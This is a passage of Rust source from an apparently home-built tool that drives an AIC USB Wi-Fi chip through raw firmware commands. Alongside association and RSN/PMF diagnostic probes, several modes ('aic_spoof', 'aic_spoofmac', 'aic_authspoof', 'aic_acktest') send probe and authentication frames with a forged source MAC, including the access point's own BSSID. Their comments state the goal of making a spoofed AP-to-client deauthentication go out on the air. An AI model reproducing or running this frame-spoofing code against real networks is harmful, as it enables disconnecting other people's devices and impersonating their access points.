            println!("AIC_SM_PROBE preconnect scan seen={} done={} (t={}ms)", seen, done, t_start.elapsed().as_millis());
        } else {
            println!("AIC_SM_PROBE preconnect scan omitido (target ya visto en scan principal)");
        }
        let (p, ie_len) = build_connect(&generic_rsn);
        let p_real = rsn_ie_real.as_deref().map(|r| build_connect(r));
        if let Some(rsn) = &rsn_ie_real {
            println!("AIC_SM_PROBE rsn_real_ie_len={} hex={}", rsn.len(), hex_str(&rsn[..rsn.len().min(64)]));
        }
        // Fijar canal explícito antes del connect (el scan salta por 39 ch y
        // puede dejar la radio en un canal distinto al del AP; SM_CONNECT
        // incluye chan pero probamos también el set explícito como el driver).
        // AIC_SM_NO_PRECH=1 omite este set (A/B vs vendor, que no lo manda).
        // Default: omitir (vendor no lo manda; cont.164).
        if std::env::var("AIC_SM_FORCE_PRECH").ok().as_deref() == Some("1") {
            let mut chp = vec![band, 0u8];
            chp.extend_from_slice(&freq.to_le_bytes());
            chp.extend_from_slice(&freq.to_le_bytes());
            chp.extend_from_slice(&0u16.to_le_bytes());
            chp.extend_from_slice(&[20u8, 0, 1, 0, 0]);
            match send_c(&h, &mut buf, "MM_SET_CHANNEL", MM_SET_CHANNEL_REQ, TASK_MM, &chp, MM_SET_CHANNEL_REQ + 1, 2000) {
                Some(cp) => println!("AIC_SM_PROBE preconnect set_channel status={} hex={}", cp.first().copied().unwrap_or(255), hex_str(&cp[..cp.len().min(16)])),
                None => println!("AIC_SM_PROBE preconnect set_channel SIN CFM"),
            }
        } else {
            println!("AIC_SM_PROBE preconnect set_channel OMITIDO (AIC_SM_NO_PRECH=1)");
        }
        // (Sin key_add previo: el vendor instala keys tras el SM_CONNECT.)
        println!("AIC_SM_PROBE connect_req len={} ie_len={} rsn=generico param_head={}", p.len(), ie_len, hex_str(&p[..p.len().min(72)]));
        match send_c(&h, &mut buf, "SM_CONNECT", SM_CONNECT_REQ, TASK_SM, &p, SM_CONNECT_CFM, 3000) {
            Some(c) => println!("AIC_SM_PROBE SM_CONNECT_CFM status={} (t={}ms)", c.first().copied().unwrap_or(255), t_start.elapsed().as_millis()),
            None => println!("AIC_SM_PROBE SM_CONNECT SIN CFM"),
        }
        let t_connect = Instant::now();
        // Espera SM_CONNECT_IND (0x1802) + observación EAPOL/gestión.
        let mut ind_status: Option<u16> = None;
        let mut sm_attempts = 0u32;
        let mut ap_idx: u8 = 0;
        let mut aid: u16 = 0;
        let mut eapol_ap = 0u32;
        let mut identity_seen = false;
        let mut real_tried = false;
        let mut last_estart = Instant::now() - Duration::from_secs(3);
        // El vendor asocia en <1 s tras el CFM; 40 s bastan para ver el
        // IND o para descartar (antes 120 s).
        let deadline = Instant::now() + Duration::from_secs(40);
        while Instant::now() < deadline {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n, Err(_) => continue,
            };
            // Paquetes IPC (CFM/IND) en el mismo URB.
            {
                let mut off = 0usize;
                while let Some((pkt, adv)) = urb_packet_at(&db[..n], off) {
                    if pkt.len() >= 16 && (pkt[2] & 0x7f) == 0x11 {
                        let id = u16::from_le_bytes([pkt[4], pkt[5]]);
                        let plen = u16::from_le_bytes([pkt[10], pkt[11]]) as usize;
                        if id == SM_CONNECT_IND && pkt.len() >= 16 + plen && plen >= 11 {
                            let prm = &pkt[16..16 + plen];
                            ind_status = Some(u16::from_le_bytes([prm[0], prm[1]]));
                            ap_idx = prm[10];
                            if prm.len() >= 820 {
                                aid = u16::from_le_bytes([prm[818], prm[819]]);
                            }
                            println!("AIC_SM_PROBE SM_CONNECT_IND status={:?} ap_idx={} aid={} plen={} (t={}ms)",
                                ind_status, ap_idx, aid, plen, t_start.elapsed().as_millis());
                            println!("AIC_SM_PROBE ind_head={}", hex_str(&prm[..prm.len().min(24)]));
                            if plen >= 20 {
                                let req_len = u16::from_le_bytes([prm[14], prm[15]]) as usize;
                                let rsp_len = u16::from_le_bytes([prm[16], prm[17]]) as usize;
                                println!("AIC_SM_PROBE ind_assoc req_ie_len={} rsp_ie_len={} band={} ch_idx={}",
                                    req_len, rsp_len, prm.get(820).copied().unwrap_or(255), prm[11]);
                                let ie = &prm[18..prm.len().min(18 + req_len + rsp_len).min(prm.len())];
                                println!("AIC_SM_PROBE ind_assoc_ie_hex={}", hex_str(ie));
                            }
                        }
                    }
                    off += adv;
                }
            }
            for (rf, f) in rx_frames(&db, n) {
                let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                // Log mgmt relevante (auth/assoc resp/req/deauth/disassoc/probe resp)
                // hacia/desde nuestra STA o BSSID para confirmar si hubo intercambio OTA.
                if ft == 0 {
                    let is_mgmt_interest = matches!(st, 0 | 1 | 2 | 3 | 5 | 10 | 11 | 12 | 13);
                    let involves_us = rf.a1 == sta || rf.a2 == sta || rf.a1 == bssid || rf.a2 == bssid || rf.a3 == bssid;
                    if is_mgmt_interest && involves_us {
                        println!("AIC_SM_PROBE_MGMT sub={} a1={} a2={} a3={} len={}",
                            st, mac_str(&rf.a1), mac_str(&rf.a2), mac_str(&rf.a3), rf.len);
                    }
                }
                if ft != 2 || rf.a2 != bssid { continue; }
                if let Some((code, eid, etype, _boff)) = parse_eapol_eap(f, rf.fc) {
                    eapol_ap += 1;
                    println!("AIC_SM_PROBE eapol_ap code={code} id={eid} type=0x{etype:02x}");
                    if code == 1 && etype == 1 { identity_seen = true; }
                }
            }
            // Segundo intento con el RSN real del beacon si el genérico no
            // asocia en 20 s (el AP puede exigir PMF/MFP y el RSN genérico
            // no lo declara). Solo una vez.
            if ind_status.is_none() && !real_tried && t_connect.elapsed() >= Duration::from_secs(20) {
                if let Some((pr, pr_len)) = &p_real {
                    real_tried = true;
                    println!("AIC_SM_PROBE retry connect RSN real ie_len={} (t={}ms)", pr_len, t_start.elapsed().as_millis());
                    match send_c(&h, &mut buf, "SM_CONNECT", SM_CONNECT_REQ, TASK_SM, pr, SM_CONNECT_CFM, 3000) {
                        Some(c) => println!("AIC_SM_PROBE SM_CONNECT_CFM rsn_real status={}", c.first().copied().unwrap_or(255)),
                        None => println!("AIC_SM_PROBE SM_CONNECT rsn_real SIN CFM"),
                    }
                    last_estart = Instant::now() - Duration::from_secs(3);
                }
            }
            // EAPOL-Start periódico desde el CFM (control-port del host):
            // wpa_supplicant/hostap lo manda tras el connect; el firmware
            // puede estar esperando M1 tras asociar y expirar si no llega.
            if ind_status == Some(0) && last_estart.elapsed() >= Duration::from_secs(2) {
                last_estart = Instant::now();
                let estart = build_aic_eapol_start(bssid, sta);
                let pkt = build_aic_data_packet(&estart, vif, ap_idx, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
                // Sin wait: esperar CFM comería el SM_CONNECT_IND si llega
                // en la ventana (la espera descarta paquetes no-CFM).
                match send_aic_data(&h, &pkt, false) {
                    Ok(_) => println!("AIC_SM_PROBE estart enviado (t={}ms)", t_start.elapsed().as_millis()),
                    Err(e) => println!("AIC_SM_PROBE estart ERR {e}"),
                }
            }
            // Reintento del connect si el MLME abortó. Si hay RSN real del
            // beacon y aún no se probó, usarlo en el primer reintento (status 1
            // con RSN genérico suele ser mismatch PMF/RSN). Sin RSN real o ya
            // probado: máximo 2 reintentos más con el mismo payload.
            if ind_status == Some(1) && sm_attempts < 3 {
                sm_attempts += 1;
                let (retry_p, retry_tag): (&[u8], &str) = if !real_tried {
                    if let Some((pr, _)) = &p_real {
                        real_tried = true;
                        (pr.as_slice(), "rsn_real")
                    } else {
                        (p.as_slice(), "generico")
                    }
                } else {
                    (p.as_slice(), "generico")
                };
                ind_status = None;
                println!("AIC_SM_PROBE retry connect #{} rsn={} (t={}ms)", sm_attempts, retry_tag, t_start.elapsed().as_millis());
                match send_c(&h, &mut buf, "SM_CONNECT", SM_CONNECT_REQ, TASK_SM, retry_p, SM_CONNECT_CFM, 3000) {
                    Some(c) => println!("AIC_SM_PROBE SM_CONNECT_CFM retry status={}", c.first().copied().unwrap_or(255)),
                    None => println!("AIC_SM_PROBE SM_CONNECT retry SIN CFM"),
                }
                last_estart = Instant::now() - Duration::from_secs(3);
            }
        }
        println!("AIC_SM_PROBE_RESULT assoc_status={:?} aid={} ap_idx={} eapol_ap={} identity={}",
            ind_status, aid, ap_idx, eapol_ap, identity_seen);
        return;
    }

    // Sonda vif STA (iter.6 WPS): crear vif estacion, fijar canal por
    // MM_SET_CHANNEL_REQ y mandar un auth: si el firmware ACKea como
    // estacion, el AP no retransmite su AuthResp en bucle (a diferencia
    // de la vif monitor de la iter.1-5). args: aic_sta_probe <BSSID> <freq>
    if md == "aic_sta_probe" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_sta_probe <BSSID> <freq> [ssid_hex]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(2412);
        let ssid_hex = std::env::args().nth(4).unwrap_or_default();
        let ssid_bytes: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        let use_mon = std::env::var("AIC_STA_MON").ok().as_deref() == Some("1")
            || std::path::Path::new(r"C:\Users\Public\aic_sta_mon.flag").exists();
        let (vif, sta) = if use_mon {
            let sta_mac = STA_M;
            let Some(v) = start_monitor_vif_mac(&h, &mut buf, sta_mac) else {
                println!("ERROR: sin vif MON"); std::process::exit(3);
            };
            if !set_monitor_channel(&h, &mut buf, freq) {
                println!("ERROR: set_monitor_channel"); std::process::exit(3);
            }
            println!("AIC_STA_PROBE mode=MONITOR vif={v}");
            (v, sta_mac)
        } else {
            let Some(vif) = bring_up(&h, &mut buf) else {
                println!("ERROR: sin vif STA");
                std::process::exit(3);
            };
            let sta = STA_M;
            println!("AIC_STA_PROBE vif={vif}");
            let band: u8 = if freq > 3000 { 1 } else { 0 };
            let mut params = vec![band, 0u8];
            params.extend_from_slice(&freq.to_le_bytes());
            params.extend_from_slice(&freq.to_le_bytes());
            params.extend_from_slice(&0u16.to_le_bytes());
            params.extend_from_slice(&[20, 0, 1, 0, 0]);
            match send_c(&h, &mut buf, "MM_SET_CHANNEL", MM_SET_CHANNEL_REQ, TASK_MM, &params, MM_SET_CHANNEL_REQ + 1, 2000) {
                Some(p) => println!("AIC_STA_PROBE set_channel CFM status={} hex={}",
                    p.first().copied().unwrap_or(255), hex_str(&p[..p.len().min(32)])),
                None => println!("AIC_STA_PROBE set_channel SIN CFM"),
            }
            (vif, sta)
        };
        let auth = build_aic_mgmt_frame(0x00B0, bssid, sta, bssid, &[0, 0, 1, 0, 0, 0]);
        let pkt = build_aic_data_packet(&auth, vif, 0xFF, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
        match send_aic_data(&h, &pkt, false) {
            Ok(_) => println!("AIC_STA_PROBE tx auth enviado (staid=0xFF mgmt)"),
            Err(e) => println!("AIC_STA_PROBE tx auth ERR {e}"),
        }
        let mut db = vec![0u8; RX_URB_BUF];
        let (mut auth_resp, mut mgmt_to_us) = (0u32, 0u32);
        let dl = Instant::now() + Duration::from_secs(2);
        while Instant::now() < dl {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n, Err(_) => continue,
            };
            for (rf, f) in rx_frames(&db, n) {
                let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                if ft == 0 && rf.a1 == sta {
                    mgmt_to_us += 1;
                    if st == 11 {
                        auth_resp += 1;
                        if auth_resp <= 4 {
                            println!("AIC_STA_PROBE auth_resp hex={}", hex_str(&f[..f.len().min(40)]));
                        }
                    }
                }
            }
        }
        println!("AIC_STA_PROBE tras_auth auth_resp={} mgmt_to_us={}", auth_resp, mgmt_to_us);
        // AssocReq (SSID por arg; si vacío usa bytes vacíos).
        let assoc = build_aic_assoc_req(bssid, sta, &ssid_bytes, None);
        let pkt2 = build_aic_data_packet(&assoc, vif, 0xFF, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
        match send_aic_data(&h, &pkt2, false) {
            Ok(_) => println!("AIC_STA_PROBE tx assoc enviado (staid=0xFF mgmt)"),
            Err(e) => println!("AIC_STA_PROBE tx assoc ERR {e}"),
        }
        let (mut assoc_resp, mut data_from_ap, mut mgmt2) = (0u32, 0u32, 0u32);
        let dl2 = Instant::now() + Duration::from_secs(6);
        while Instant::now() < dl2 {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n, Err(_) => continue,
            };
            for (rf, f) in rx_frames(&db, n) {
                let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                if ft == 0 && rf.a1 == sta {
                    mgmt2 += 1;
                    if st == 1 {
                        assoc_resp += 1;
                        if assoc_resp <= 3 {
                            println!("AIC_STA_PROBE assoc_resp hex={}", hex_str(&f[..f.len().min(48)]));
                        }
                    }
                }
                if ft == 2 && rf.a2 == bssid { data_from_ap += 1; }
            }
        }
        println!("AIC_STA_PROBE_RESULT auth_resp={} mgmt_to_us={} assoc_resp={} mgmt2={} data_ap={}",
            auth_resp, mgmt_to_us, assoc_resp, mgmt2, data_from_ap);
        return;
    }

    // Sonda MM_SET_FILTER (iter.6c WPS): la vif STA fija canal pero no
    // entrega RX al host; probar candidatos de filtro (structs de 4
    // bytes bcns/mgmt/data/misc tipo rwnx) hasta que lleguen beacons.
    // args: aic_sta_filter_probe <freq> <bssid> <ssid_hex>
    if md == "aic_sta_filter_probe" {
        let freq: u16 = std::env::args().nth(2).and_then(|s| s.parse().ok()).unwrap_or(2412);
        let bssid = std::env::args().nth(3).and_then(|s| parse_mac(&s));
        let ssid_hex = std::env::args().nth(4).unwrap_or_default();
        let ssid_bytes: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        let Some(vif) = bring_up(&h, &mut buf) else {
            println!("ERROR: sin vif STA");
            std::process::exit(3);
        };
        let band: u8 = if freq > 3000 { 1 } else { 0 };
        let mut params = vec![band, 0u8];
        params.extend_from_slice(&freq.to_le_bytes());
        params.extend_from_slice(&freq.to_le_bytes());
        params.extend_from_slice(&0u16.to_le_bytes());
        params.extend_from_slice(&[20, 0, 1, 0, 0]);
        match send_c(&h, &mut buf, "MM_SET_CHANNEL", MM_SET_CHANNEL_REQ, TASK_MM, &params, MM_SET_CHANNEL_REQ + 1, 2000) {
            Some(p) => println!("AIC_STA_FILTER set_channel status={}", p.first().copied().unwrap_or(255)),
            None => println!("AIC_STA_FILTER set_channel SIN CFM"),
        }
        let mut db = vec![0u8; RX_URB_BUF];
        let drain_count = |h: &DeviceHandle<Context>, db: &mut [u8], secs: u64| -> (u32, u32, u32) {
            // (beacons, data_total, mgmt_to_us)
            let (mut bcns, mut data, mut tous) = (0u32, 0u32, 0u32);
            let dl = Instant::now() + Duration::from_secs(secs);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), db, Duration::from_millis(300)) {
                    Ok(n) => n, Err(_) => continue,
                };
                for (rf, _f) in rx_frames(db, n) {
                    let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && st == 8 { bcns += 1; }
                    if ft == 2 { data += 1; }
                    if ft == 0 && rf.a1 == STA_M { tous += 1; }
                }
            }
            (bcns, data, tous)
        };
        let (b0, d0, t0) = drain_count(&h, &mut db, 2);
        println!("AIC_STA_FILTER baseline beacons={} data={} mgmt_to_us={}", b0, d0, t0);
        let cands: [&[u8]; 4] = [&[1, 1, 1, 1], &[0xFF, 0xFF, 0xFF, 0xFF], &[0x0F, 0, 0, 0], &[0x1F, 0, 0, 0]];
        let mut best = 0u32;
        let mut best_idx = -1i32;
        for (ci, cand) in cands.iter().enumerate() {
            match send_c(&h, &mut buf, "MM_SET_FILTER", MM_SET_FILTER_REQ, TASK_MM, cand, MM_SET_FILTER_REQ + 1, 1500) {
                Some(p) => println!("AIC_STA_FILTER cand{} params={:02x?} CFM status={} hex={}",
                    ci, cand, p.first().copied().unwrap_or(255), hex_str(&p[..p.len().min(16)])),
                None => println!("AIC_STA_FILTER cand{} SIN CFM", ci),
            }
            let (b, d, t) = drain_count(&h, &mut db, 2);
            println!("AIC_STA_FILTER cand{} beacons={} data={} mgmt_to_us={}", ci, b, d, t);
            if b > best { best = b; best_idx = ci as i32; }
        }
        println!("AIC_STA_FILTER_RESULT base_beacons={} best_cand={} best_beacons={}", b0, best_idx, best);
        if best > 0 {
            // Hay entrega RX: probar auth+assoc por la STA en este estado.
            let sta = STA_M;
            let auth = build_aic_mgmt_frame(0x00B0, bssid.unwrap_or([0; 6]), sta, bssid.unwrap_or([0; 6]), &[0, 0, 1, 0, 0, 0]);
            let pkt = build_aic_data_packet(&auth, vif, 0, AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &pkt, false);
            std::thread::sleep(Duration::from_millis(200));
            let assoc = build_aic_assoc_req(bssid.unwrap_or([0; 6]), sta, &ssid_bytes, None);
            let pkt2 = build_aic_data_packet(&assoc, vif, 0, AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &pkt2, false);
            let (mut assoc_seen, mut auth_seen) = (0u32, 0u32);
            let dl = Instant::now() + Duration::from_secs(5);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n, Err(_) => continue,
                };
                for (rf, f) in rx_frames(&db, n) {
                    let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && rf.a1 == sta && st == 11 { auth_seen += 1; }
                    if ft == 0 && rf.a1 == sta && st == 1 {
                        assoc_seen += 1;
                        if f.len() >= 28 {
                            println!("AIC_STA_FILTER assoc_resp status={}", u16::from_le_bytes([f[26], f[27]]));
                        }
                    }
                }
            }
            println!("AIC_STA_FILTER auth+assoc tras filtro: auth_resp={} assoc_resp={}", auth_seen, assoc_seen);
        }
        return;
    }

    // Diagnostico RSN/PMF del AP: lee el RSN IE del beacon/probe response.
    if md == "aic_rsn" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_rsn <BSSID> <freq> [secs]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let secs: u64 = std::env::args().nth(4).and_then(|s| s.parse().ok()).unwrap_or(6);
        let Some(_vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        let mut db = vec![0u8; RX_URB_BUF];
        let dl = Instant::now() + Duration::from_secs(secs);
        while Instant::now() < dl {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n,
                Err(_) => continue,
            };
            for (rf, f) in rx_frames(&db, n) {
            if rf.a2 != bssid {
                continue;
            }
            let st = (rf.fc >> 4) & 0xf;
            if (rf.fc & 0x0c) != 0 || (st != 8 && st != 5) {
                continue;
            }
            let ssid = parse_beac(f).0;
            // mgmt 24 B + fixed 12 B (timestamp 8, interval 2, capab 2)
            let ies = &f[36.min(f.len())..];
            let mut i = 0usize;
            while i + 2 <= ies.len() {
                let id = ies[i];
                let l = ies[i + 1] as usize;
                let end = (i + 2 + l).min(ies.len());
                if id == 48 {
                    let rsn = &ies[i + 2..end];
                    println!("AIC_RSN bssid={} ssid={:?} ie={}", mac_str(&bssid), ssid, hex_str(rsn));
                    if rsn.len() >= 2 {
                        println!("  version={}", u16::from_le_bytes([rsn[0], rsn[1]]));
                    }
                    // capabilities = ultimos 2 bytes si la longitud cuadra
                    if rsn.len() >= 4 {
                        let cap = u16::from_le_bytes([rsn[rsn.len() - 2], rsn[rsn.len() - 1]]);
                        println!("  capab=0x{cap:04x} MFPC={} MFPR={}",
                            (cap >> 7) & 1, (cap >> 6) & 1);
                    }
                    // AKM suites: tras version(2)+group(4)+pairwise
                    if rsn.len() >= 8 {
                        let pc = u16::from_le_bytes([rsn[6], rsn[7]]) as usize;
                        let akm_off = 8 + pc * 4;
                        if akm_off + 2 <= rsn.len() {
                            let ac = u16::from_le_bytes([rsn[akm_off], rsn[akm_off + 1]]) as usize;
                            for k in 0..ac.min(4) {
                                let o = akm_off + 2 + k * 4;
                                if o + 4 <= rsn.len() {
                                    let t = rsn[o + 3];
                                    let name = match t {
                                        1 => "802.1X", 2 => "PSK", 4 => "FT-PSK",
                                        8 => "SAE", 9 => "FT-SAE", 18 => "OWE", _ => "?",
                                    };
                                    println!("  akm[{k}]={name} (type {t})");
                                }
                            }
                        }
                    }
                    return;
                }
                i = end;
            }
            }
        }
        println!("AIC_RSN no RSN IE from {}", mac_str(&bssid));
        return;
    }
    // Diagnostico: mide el bit ACK del firmware para frames con SA propia vs
    // SA falsificada (BSSID del AP). Si el firmware descarta SA spoofed, el
    // deauth "de AP a cliente" no sale al aire aunque TXDONE=true.
    if md == "aic_acktest" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_acktest <BSSID> <freq> [ssid]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let ssid = std::env::args().nth(4).unwrap_or_default();
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        let cases: [(u32, &str); 4] = [
            (AIC_TXSTATUS_NEED_CFM, "SA=vif need_cfm auto"),
            (AIC_TXSTATUS_NEED_CFM | AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ, "SA=vif need_cfm+6M"),
            (AIC_TXSTATUS_NEED_CFM, "SA=BSSID need_cfm auto"),
            (AIC_TXSTATUS_NEED_CFM | AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ, "SA=BSSID need_cfm+6M"),
        ];
        for (idx, (status, label)) in cases.iter().enumerate() {
            let sa = if idx < 2 { MON_M } else { bssid };
            let frame = build_aic_probe_req(bssid, sa, ssid.as_bytes());
            let pkt = build_aic_data_packet(&frame, vif, 0xFF, *status, TXU_CNTRL_MGMT);
            match send_aic_data(&h, &pkt, true) {
                Ok(Some(c)) => println!("AIC_ACKTEST {label}: status={} TXDONE={} ACK={}",
                    c.status, c.tx_done(), c.acknowledged()),
                Ok(None) => println!("AIC_ACKTEST {label}: sin CFM"),
                Err(e) => println!("AIC_ACKTEST {label}: ERR {e}"),
            }
            std::thread::sleep(Duration::from_millis(250));
        }
        return;
    }
    // Decisivo: comprueba si el firmware transmite frames con SA falsificada.
    // Probe request con SA=fake -> si el AP responde a a1=fake, el spoofing
    // funciona (y el deauth con SA=BSSID deberia salir al aire).
    if md == "aic_spoof" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_spoof <BSSID> <freq> [ssid] [fake_mac]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let ssid = std::env::args().nth(4).unwrap_or_default();
        let fake = std::env::args().nth(5).and_then(|s| parse_mac(&s))
            .unwrap_or([0x02, 0x11, 0x22, 0x33, 0x44, 0x55]);
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        println!("AIC_SPOOF bssid={} freq={freq} own={} fake={} ssid={:?}",
            mac_str(&bssid), mac_str(&MON_M), mac_str(&fake), ssid);
        let cases: [([u8; 6], &str); 2] = [(MON_M, "own SA"), (fake, "spoofed SA")];
        for (sa, label) in cases {
            let frame = build_aic_probe_req(bssid, sa, ssid.as_bytes());
            let pkt = build_aic_data_packet(&frame, vif, 0xFF,
                AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
            match send_aic_data(&h, &pkt, true) {
                Ok(Some(c)) => println!("[tx] {label}: TXDONE={} status={}", c.tx_done(), c.status),
                Ok(None) => println!("[tx] {label}: sin CFM"),
                Err(e) => { println!("[tx] {label}: ERR {e}"); continue; }
            }
            let mut db = vec![0u8; RX_URB_BUF];
            let (mut rsp_to_sa, mut rsp_total) = (0u32, 0u32);
            let dl = Instant::now() + Duration::from_secs(3);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, _) in rx_frames(&db, n) {
                let st = (rf.fc >> 4) & 0xf;
                if (rf.fc & 0x0c) != 0 || st != 5 || rf.a2 != bssid {
                    continue;
                }
                rsp_total += 1;
                if rf.a1 == sa { rsp_to_sa += 1; }
                }
            }
            println!("AIC_SPOOF_RESULT {label}: probe_resp={rsp_total} to_that_sa={rsp_to_sa}");
            if label.starts_with("spoof") {
                if rsp_to_sa > 0 {
                    println!("SPOOF CONFIRMADO: el AP respondio a la MAC falsificada {}. El deauth con SA=BSSID SI sale al aire.", mac_str(&fake));
                } else {
                    println!("SPOOF NO CONFIRMADO: el AP no respondio a la MAC falsificada {}. El firmware probablemente descarta SA spoofed -> deauth de-AP no puede funcionar.", mac_str(&fake));
                }
            }
        }
        return;
    }
    // Igual que aic_spoof pero creando el vif monitor con la MAC falsa: si el AP
    // responde a esa MAC, basta con crear el vif con la MAC del AP para que el
    // deauth con SA=BSSID salga al aire.
    if md == "aic_spoofmac" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_spoofmac <BSSID> <freq> [ssid] [fake_mac]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let ssid = std::env::args().nth(4).unwrap_or_default();
        let fake = std::env::args().nth(5).and_then(|s| parse_mac(&s))
            .unwrap_or([0x02, 0x11, 0x22, 0x33, 0x44, 0x55]);
        let Some(vif) = start_monitor_vif_mac(&h, &mut buf, fake) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        println!("AIC_SPOOFMAC bssid={} freq={freq} vif={} ssid={:?}",
            mac_str(&bssid), mac_str(&fake), ssid);
        let frame = build_aic_probe_req(bssid, fake, ssid.as_bytes());
        let pkt = build_aic_data_packet(&frame, vif, 0xFF,
            AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
        match send_aic_data(&h, &pkt, true) {
            Ok(Some(c)) => println!("[tx] vif-MAC SA: TXDONE={} status={}", c.tx_done(), c.status),
            Ok(None) => println!("[tx] vif-MAC SA: sin CFM"),
            Err(e) => println!("[tx] vif-MAC SA: ERR {e}"),
        }
        let mut db = vec![0u8; RX_URB_BUF];
        let (mut rsp_to_sa, mut rsp_total) = (0u32, 0u32);
        let dl = Instant::now() + Duration::from_secs(3);
        while Instant::now() < dl {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n,
                Err(_) => continue,
            };
            for (rf, _) in rx_frames(&db, n) {
            let st = (rf.fc >> 4) & 0xf;
            if (rf.fc & 0x0c) != 0 || st != 5 || rf.a2 != bssid {
                continue;
            }
            rsp_total += 1;
            if rf.a1 == fake { rsp_to_sa += 1; }
            }
        }
        println!("AIC_SPOOFMAC_RESULT probe_resp={rsp_total} to_vif_mac={rsp_to_sa}");
        if rsp_to_sa > 0 {
            println!("VIF-MAC CONFIRMADO: el AP respondio a {} (MAC del vif). El deauth con vif MAC=BSSID saldra al aire.", mac_str(&fake));
        } else {
            println!("VIF-MAC NO CONFIRMADO: el AP no respondio a {}; el firmware no usa la MAC del vif como SA de TX.", mac_str(&fake));
        }
        return;
    }
    // Prueba determinista de spoofing: Authentication request (0xb0) con SA
    // elegida. El AP SIEMPRE responde a un auth open; si la respuesta va a la
    // SA elegida, el frame salio al aire con esa SA. Ademas imprime el a1 de
    // cada respuesta para detectar si el firmware sustituye la SA.
    if md == "aic_authspoof" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_authspoof <BSSID> <freq> [vif_mac] [sa]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let vif_mac = std::env::args().nth(4).and_then(|s| parse_mac(&s))
            .unwrap_or([0x02, 0x11, 0x22, 0x33, 0x44, 0x55]);
        let sa = std::env::args().nth(5).and_then(|s| parse_mac(&s)).unwrap_or(vif_mac);
        let Some(vif) = start_monitor_vif_mac(&h, &mut buf, vif_mac) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        println!("AIC_AUTHSPOOF bssid={} freq={freq} vif={} sa={}",
            mac_str(&bssid), mac_str(&vif_mac), mac_str(&sa));
        // body: auth_alg=0 (open), auth_trans_seq=1, status=0
        let frame = build_aic_mgmt_frame(0x00B0, bssid, sa, bssid, &[0, 0, 1, 0, 0, 0]);
        let pkt = build_aic_data_packet(&frame, vif, 0xFF,
            AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
        match send_aic_data(&h, &pkt, true) {
